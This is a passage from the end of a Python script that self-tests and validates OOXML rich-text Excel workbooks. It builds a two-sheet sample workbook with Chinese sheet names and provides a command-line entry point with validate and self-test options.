            format_evidence_cell(v) if r == 2 and c == 3 else
            format_difficulty_idea_cell(v) if r == 2 and c == 4 else
            format_callout_cell(v) if r == 2 and c == 5 else
            format_unit_badge_cell(v) if r == 2 and c == 6 else None
        ),
    )
    write_workbook(out_path, [("命题与预期策略", s1), ("场景与单元示例", s2)])
    print("SELF_TEST_OK:", validate_xlsx(out_path))


def main() -> None:
    parser = argparse.ArgumentParser(description="Validate or self-test OOXML rich-text Excel workbooks.")
    parser.add_argument("--validate", metavar="XLSX", help="Validate an existing .xlsx workbook")
    parser.add_argument("--self-test", metavar="OUT_XLSX", help="Generate and validate a sample rich-text .xlsx")
    args = parser.parse_args()
    if args.validate:
        print("VALID:", validate_xlsx(args.validate))
    elif args.self_test:
        _run_self_test(args.self_test)
    else:
        parser.print_help()


if __name__ == "__main__":
    main()
